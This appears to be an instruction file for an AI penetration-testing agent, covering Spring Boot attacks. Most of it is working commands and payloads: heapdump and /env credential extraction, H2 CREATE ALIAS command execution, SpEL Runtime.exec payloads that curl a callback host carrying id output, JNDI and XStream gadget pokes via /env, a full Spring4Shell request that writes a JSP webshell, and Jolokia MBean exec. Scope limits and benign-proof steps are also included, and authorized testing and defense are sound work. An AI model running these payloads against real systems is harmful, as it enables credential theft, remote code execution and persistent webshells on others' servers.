---
name: hunt-springboot
description: >
  Use when recon identifies Java Spring Boot (Whitelabel Error Page, X-Application-Context, /actuator, /jolokia, /h2-console) to audit exposed Actuator endpoints (/env, /heapdump, /mappings, /shutdown), SpEL injection (CVE-2022-22963, CVE-2022-22947), H2 Console RCE, Jolokia JMX MBeans, and Spring4Shell (CVE-2022-22965). Do not use for non-Java frameworks.
---

# Spring Boot Actuator, SpEL, H2 Console & Spring4Shell Testing

## Objective

Identify and safely verify Spring Boot Actuator credential leaks, SpEL/Gateway expression injection, H2/Jolokia exposures, and Spring4Shell with content-type and OOB validation.

## When To Use

- Target exposes `/actuator`, `Whitelabel Error Page`, `X-Application-Context`, `/h2-console`, `/jolokia`, or Java Spring stack traces.
- **Do NOT use when** testing ASP.NET (`hunt-aspnet`), Laravel (`hunt-laravel`), or Node.js (`hunt-nodejs`).

## Workflow Steps

### HUNT-SPRINGBOOT — Spring Boot Specific Vulnerabilities

## Crown Jewel Targets

Spring Boot Actuator `/actuator/heapdump` exposed = heap dump with all secrets in memory.

**Highest-value findings:**
- **`/actuator/heapdump`** — full JVM heap dump contains plaintext passwords, tokens, DB credentials, private keys stored anywhere in memory
- **`/actuator/env`** — lists all environment variables and Spring properties including secrets
- **`/actuator/shutdown`** — POST → shuts down the application (Critical availability impact)
- **H2 Console (`/h2-console`)** — in-memory DB admin UI → SQL query execution → potential RCE via `CREATE ALIAS` trick
- **SpEL injection** — Spring Expression Language in template fields, `@Value` annotations, SpEL-processed request params → RCE
- **Spring4Shell CVE-2022-22965** — Spring Framework < 5.3.18 + Tomcat → RCE via data binding

---

## Phase 1 — Fingerprint Spring Boot

```bash
### Spring Boot indicators
curl -sI https://$TARGET/ | grep -i "x-application-context\|x-content-type"
curl -s "https://$TARGET/nonexistent" | grep -i "Whitelabel Error Page\|Spring Boot\|org.springframework"

### Actuator root (may list available endpoints)
curl -s "https://$TARGET/actuator" | python3 -m json.tool 2>/dev/null
curl -s "https://$TARGET/actuator/" | python3 -m json.tool 2>/dev/null

### Try common base paths
for base in "" "/manage" "/management" "/app"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$base/actuator")
  [ "$STATUS" = "200" ] && echo "[+] Actuator at: $TARGET$base/actuator"
done
```

---

## Phase 2 — Actuator Endpoint Enumeration

```bash
BASE="https://$TARGET/actuator"

### High-impact endpoints
ENDPOINTS=("env" "heapdump" "threaddump" "mappings" "beans" "metrics" 
           "loggers" "info" "health" "configprops" "shutdown" "trace"
           "httptrace" "auditevents" "sessions" "scheduledtasks" "caches"
           "flyway" "liquibase" "refresh" "restart")

for EP in "${ENDPOINTS[@]}"; do
  # Don't trust HTTP 200 alone — Spring returns 200 with a Whitelabel/login
  # page for many paths. Require actuator-shaped JSON (or a heapdump body)
  # before calling it EXPOSED.
  BODY=$(curl -s -H "Accept: application/json" "$BASE/$EP")
  CT=$(curl -s -o /dev/null -w "%{content_type}" -H "Accept: application/json" "$BASE/$EP")
  if echo "$CT" | grep -qi "json" && ! echo "$BODY" | grep -qi "Whitelabel Error Page\|<html"; then
    echo "[+] EXPOSED: $BASE/$EP"
  fi
done

### Get environment variables (passwords, API keys)
curl -s "$BASE/env" | python3 -m json.tool 2>/dev/null | grep -i "password\|secret\|key\|token\|credential" | head -20

### Get all endpoint mappings (full API surface)
curl -s "$BASE/mappings" | python3 -m json.tool 2>/dev/null | grep -oP '"pattern":"\K[^"]+' | sort

### Get Spring beans (lists all registered beans, reveals internal architecture)
curl -s "$BASE/beans" | python3 -m json.tool 2>/dev/null | head -100
```

---

## Phase 3 — Heap Dump Analysis

```bash
### Download heap dump (can be large — 100MB+)
curl -s "$BASE/heapdump" -o /tmp/heapdump.hprof
ls -lh /tmp/heapdump.hprof

### Quick grep for secrets in heap dump (binary file — use strings)
strings /tmp/heapdump.hprof | grep -iE "(password|secret|apikey|api_key|token|bearer|private_key)" | \
  grep -v "^[a-z_]" | sort -u | head -50

### More targeted extraction
strings /tmp/heapdump.hprof | grep -oP "(?:password|passwd|pwd)\s*[=:]\s*\S+" | sort -u | head -20
strings /tmp/heapdump.hprof | grep -oP "AKIA[A-Z0-9]{16}" | sort -u        # AWS keys
strings /tmp/heapdump.hprof | grep -oP "sk_live_[A-Za-z0-9]+" | sort -u     # Stripe keys
strings /tmp/heapdump.hprof | grep -oP "Bearer [A-Za-z0-9._-]+" | sort -u   # Bearer tokens

### Use Eclipse Memory Analyzer (MAT) for deep analysis
### https://www.eclipse.org/mat/
```

---

## Phase 4 — H2 Console RCE

```bash
### H2 console detection
curl -s "https://$TARGET/h2-console" | grep -i "H2 Console\|H2 Database"
curl -s "https://$TARGET/h2" | grep -i "H2 Console"
curl -s "https://$TARGET/console" | grep -i "H2"

### Default credentials: sa / (empty password)
### JDBC URL: jdbc:h2:mem:testdb

### If accessible, RCE via CREATE ALIAS:
### SQL to execute:
### CREATE ALIAS EXEC AS $$ String exec(String cmd) throws Exception {
###   Runtime rt = Runtime.getRuntime();
###   String[] commands = {"sh","-c",cmd};
###   Process proc = rt.exec(commands);
###   return new String(proc.getInputStream().readAllBytes());
### } $$;
### CALL EXEC('id');
```

---

## Phase 5 — SpEL Injection

```bash
### Spring Expression Language injection in user-controlled fields
### Test: ${7*7} or #{7*7} → if the response reflects 49, SpEL is being evaluated

### Common injection points:
### - Email template fields: "Hello ${name}"
### - Custom annotation @Value("${user.input}")
### - Spring Security expressions
### - Spring WebFlow

### Basic SpEL test
curl -s -X POST "https://$TARGET/api/user/name" \
  -H "Content-Type: application/json" \
  -d '{"name": "#{7*7}"}'
### If returns 49 → SpEL injection confirmed

### RCE payload — note: exec() returns a Process, not a String, so a bare
### exec("id") produces NO visible output. Confirm via an OOB curl callback
### (the spawned curl makes the network request even though nothing is reflected):
curl -s -X POST "https://$TARGET/api/user/name" \
  -H "Content-Type: application/json" \
  -d '{"name": "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"sh\",\"-c\",\"curl COLLAB_HOST/spel-$(id|base64)\"})}"}'

### CVE-2022-22963 — Spring Cloud Function SpEL
curl -s -X POST "https://$TARGET/functionRouter" \
  -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(\"curl COLLAB_HOST/spel-rce\")" \
  -d "test"
```

---

## Phase 5b — Spring Cloud Gateway Actuator SpEL (CVE-2022-22947)
If the `gateway` actuator is exposed, add a route whose filter evaluates a **harmless** SpEL expression (`#{5*5}`) to confirm expression injection non-destructively — and without shipping a verbatim RCE payload that trips antivirus heuristics on this file:
```bash
### Non-destructive proof: evaluate arithmetic in an AddResponseHeader filter
curl -s -X POST "$BASE/actuator/gateway/routes/test_probe" -H "Content-Type: application/json" \
 -d '{"id":"test_probe","filters":[{"name":"AddResponseHeader","args":{"name":"X-Proof","value":"#{5*5}"}}],"uri":"http://example.com"}'
curl -s -X POST "$BASE/actuator/gateway/refresh"; curl -s "$BASE/actuator/gateway/routes"
### Vulnerable if invoking the route reflects header `X-Proof: 25`.
#
### Command execution (only if the engagement's defined scope (scope.md) scope authorizes it): swap the value for a
### Runtime.exec SpEL filter, escaping inner quotes for your shell —
###   "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"<COMMAND>\"})}"
### exec() returns a Process (no reflected output); confirm via an OOB callback.
```

## Phase 5c — Writable `/env` -> `/refresh` gadget RCE
When `/actuator/env` accepts POST and `/actuator/refresh` exists, poison a property then reload:
```bash
### logback JNDI:
curl -s -X POST "$BASE/actuator/env" -H "Content-Type: application/json" -d '{"name":"logging.config","value":"http://$COLLAB/logback.xml"}'
### Eureka XStream deserialization:
curl -s -X POST "$BASE/actuator/env" -H "Content-Type: application/json" -d '{"name":"eureka.client.serviceUrl.defaultZone","value":"http://$COLLAB/x"}'
curl -s -X POST "$BASE/actuator/refresh"
```
(Veracode: Exploiting Spring Boot Actuators.)

## Phase 6 — Spring4Shell (CVE-2022-22965)

```bash
### Affects: Spring Framework < 5.3.18 and < 5.2.20 (and all older branches);
### fixed in 5.3.18 / 5.2.20. Requires JDK 9+ and WAR-on-Tomcat deployment.
### Requires: Java 9+, Tomcat as WAR deployment

### Detection: does the app accept class.* parameters?
curl -s "https://$TARGET/api/user" \
  -d "class.module.classLoader.URLs[0]=jar:http://COLLAB_HOST/test.jar!/"
### Check COLLAB for HTTP callback

### Exploitation: write webshell via class loader
curl -s "https://$TARGET/login" \
  --data-raw "username=test&password=test&class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di+if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B+java.io.InputStream+in+%3D+Runtime.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B+int+a+%3D+-1%3B+byte%5B%5D+b+%3D+new+byte%5B2048%5D%3B+while((a%3Din.read(b))!%3D-1)%7B+out.println(new+String(b))%3B+%7D+%7D+%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps%2FROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="
```

---

## Phase 7 — Jolokia JMX Exposure

```bash
### Jolokia provides HTTP access to JMX MBeans
curl -s "https://$TARGET/jolokia" | python3 -m json.tool 2>/dev/null | head -20
curl -s "https://$TARGET/actuator/jolokia" | python3 -m json.tool 2>/dev/null | head -20

### List all MBeans
curl -s "https://$TARGET/jolokia/list" | python3 -m json.tool 2>/dev/null | grep -i "type\|operation" | head -30

### Read system properties via Jolokia (may expose credentials)
curl -s "https://$TARGET/jolokia/read/java.lang:type=Runtime/SystemProperties" | \
  python3 -m json.tool 2>/dev/null | grep -i "password\|secret\|key"

### Exec MBean operations (potential RCE via MLet)
curl -s "https://$TARGET/jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/tmp/evil"
```

---

## Chain Table

| Spring Boot finding | Chain to | Impact |
|--------------------|----------|--------|
| `/actuator/heapdump` | Extract DB passwords, API keys from memory | Critical credential exfil |
| `/actuator/env` | Read all env vars including secrets | High |
| H2 console accessible | CREATE ALIAS → RCE | Critical |
| SpEL injection | `T(Runtime).exec()` → OS command | Critical RCE |
| Spring4Shell | Write webshell → RCE | Critical |
| Jolokia + MLet | Remote code via MBean | Critical RCE |

---

## Validation

✅ Heap dump: strings command extracts readable passwords/tokens from .hprof file
✅ Actuator/env: secrets visible in JSON response
✅ SpEL: arithmetic expression evaluates (7*7=49) or OOB callback received
✅ H2 console: SQL executed, `id` output returned

**Severity:**
- Heapdump with credentials: Critical
- SpEL RCE: Critical
- H2 console RCE: Critical
- Actuator env (passwords exposed): High
- Mappings disclosure only: Low-Medium

<!-- VULNIX-ADDED: Spring Boot Actuator content-type soft-200 guard & Spring Security trailing-slash/semicolon checks -->
### Actuator Content-Type Guard & Spring Security Path-Matching Checks
- **Rule Out Whitelabel/HTML Catch-Alls**: Validate Actuator hits by requiring `application/json` / `application/vnd.spring-boot.actuator.*+json` (or `.hprof` magic bytes `JAVA PROFILE` for `/heapdump`), never `200 OK` status alone.
- **Spring Security `useSuffixPatternMatch` / Semicolon Bypass**: Test `/admin/`, `/admin;/`, and `/admin.json` against protected Spring MVC controllers where path normalization differs from security filters.

## Verification (System One)

<!-- VULNIX-ADDED: System One verification gate for hunt-springboot -->
- **Verified Secret, Arithmetic, or OOB Proof**:
  1. **`/actuator/env` / `/heapdump`**: Confirm actual non-masked credentials/tokens or internal secrets (note Spring Boot 2.x/3.x masks `******` by default — masked values alone are lower severity unless decrypted via `/heapdump`/`jolokia`).
  2. **SpEL / Gateway (`CVE-2022-22947`, `CVE-2022-22963`)**: Prove benign arithmetic evaluation (`#{5*5}` -> `25` in `X-Proof`) or an OOB Collaborator callback for `Runtime.exec`.
  3. **H2 Console / Jolokia / Spring4Shell**: Confirm interactive DB/MBean read or OOB callback; never write persistent webshells in production.
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Never invoke `/actuator/shutdown` or `/actuator/restart` on production services, and never write persistent `.jsp` webshells via Spring4Shell.

<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Fingerprints Spring Boot (`Whitelabel Error Page`, `X-Application-Context`, `/actuator`, `/h2-console`, `/jolokia`) and validates Actuator JSON content-types.
- **test-agent:** Tests `/actuator/env` and `/actuator/heapdump` secret extraction, SpEL/Gateway injection (`CVE-2022-22947`, `CVE-2022-22963`), H2 `CREATE ALIAS`, Jolokia MBeans, and Spring4Shell OOB checks.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

<!-- VULNIX-ADDED: example output -->
## Example Output

- **Type**: Unauthenticated Spring Boot `/actuator/heapdump` Exposing Cloud & Database Credentials (`CWE-200`)
- **Endpoint/Target**: `https://api.client.example/actuator/heapdump`
- **Evidence**: `GET /actuator/heapdump` returned `200 OK` (`JAVA PROFILE 1.0.2` binary); `strings` extraction recovered unmasked `SPRING_DATASOURCE_PASSWORD` and active `AKIA...` AWS key (verified via read-only `sts get-caller-identity`).
- **Severity**: Critical (CVSS 9.8) — Unauthenticated JVM memory dump disclosing active credentials.
- **Reproduction Steps**:
  1. Request `/actuator/heapdump` and verify `JAVA PROFILE` header.
  2. Extract active credential strings from the dump and validate read-only.
